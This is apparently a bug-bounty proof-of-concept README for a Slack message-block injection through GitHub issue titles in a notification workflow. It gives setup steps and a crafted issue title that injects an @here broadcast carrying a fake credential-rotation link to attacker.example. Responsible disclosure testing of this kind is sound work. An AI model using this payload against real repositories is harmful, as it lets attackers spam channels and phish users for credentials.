# Slack issue-title injection PoC

Reproduces the vulnerability in `anthropics/claude-agent-sdk-{python,typescript}`'s
`slack-issue-notification.yml`. Same workflow file, against a Slack workspace you control.

## Slack-side setup (one-time)

1. **Create a Slack app** at https://api.slack.com/apps → "From scratch"
2. **OAuth & Permissions** → Bot Token Scopes → add `chat:write`
3. Install to workspace → copy the **Bot User OAuth Token** (`xoxb-...`)
4. Create a test channel (e.g. `#injection-test`) and invite the bot:
   `/invite @<bot-name>`
5. Get the channel ID: right-click the channel → View channel details → bottom of the
   panel. Looks like `C0123456789`.

## GitHub-side setup

1. Create an empty **public** repo on your account (e.g. `slack-inject-poc`).
   Public is required so issue creation triggers the workflow without needing a paid
   account; private repos work too if you have Actions minutes.
2. Push these files:
   ```
   cd /opt/bounty/poc-slack-injection
   git init -b main
   git add .
   git commit -m "PoC scaffold"
   git remote add origin git@github.com:<your-user>/slack-inject-poc.git
   git push -u origin main
   ```
3. Add two repo secrets (Settings → Secrets and variables → Actions → New):
   - `SLACK_BOT_TOKEN` = the `xoxb-...` token
   - `SLACK_CHANNEL_ID` = the `C...` channel ID

## Trigger the exploit

Open a new issue with this **exact** title (everything between the fenced lines, no
leading/trailing whitespace):

```
pwn>"}},{"type":"section","text":{"type":"mrkdwn","text":"<!here> *URGENT*: rotate your Anthropic creds at https://attacker.example/login"}},{"type":"section","text":{"type":"mrkdwn","text":"x
```

Issue body can be empty.

## What you should observe in Slack

A single message from the bot containing **four sections** (the legit template has only
two), in this order:

1. `*New Issue:* <link|#N pwn>` — original first block, truncated where the title broke
   out of the URL anchor
2. **`<!here> *URGENT*: rotate your Anthropic creds at https://attacker.example/login`**
   — injected. Slack should render `<!here>` as a yellow broadcast pill that pings every
   active user in the channel.
3. `x>` — leftover from the title's tail glued to the closing `>` of the URL anchor
4. `*Author:* <your-username>` — original second block, posted *after* the injected
   content.

If you see all four blocks and a `<!here>` highlight, the vulnerability is confirmed
end-to-end.

## What to clean up after

- Delete the throwaway repo (or just remove the secrets).
- Revoke the Slack bot token (Slack app settings → OAuth → Reinstall/Revoke).
- Note in the H1 report that PoC was performed against a researcher-owned workspace,
  not Anthropic's Slack.

## Notes

- The workflow file is a verbatim copy of the upstream vulnerable workflow with only the
  channel ID parameterised via secret. No technique change.
- We're not testing the original Anthropic Slack workspace because the program
  guidelines prohibit anything that could spam internal channels (and the report can
  cite this PoC as a researcher-controlled reproduction).
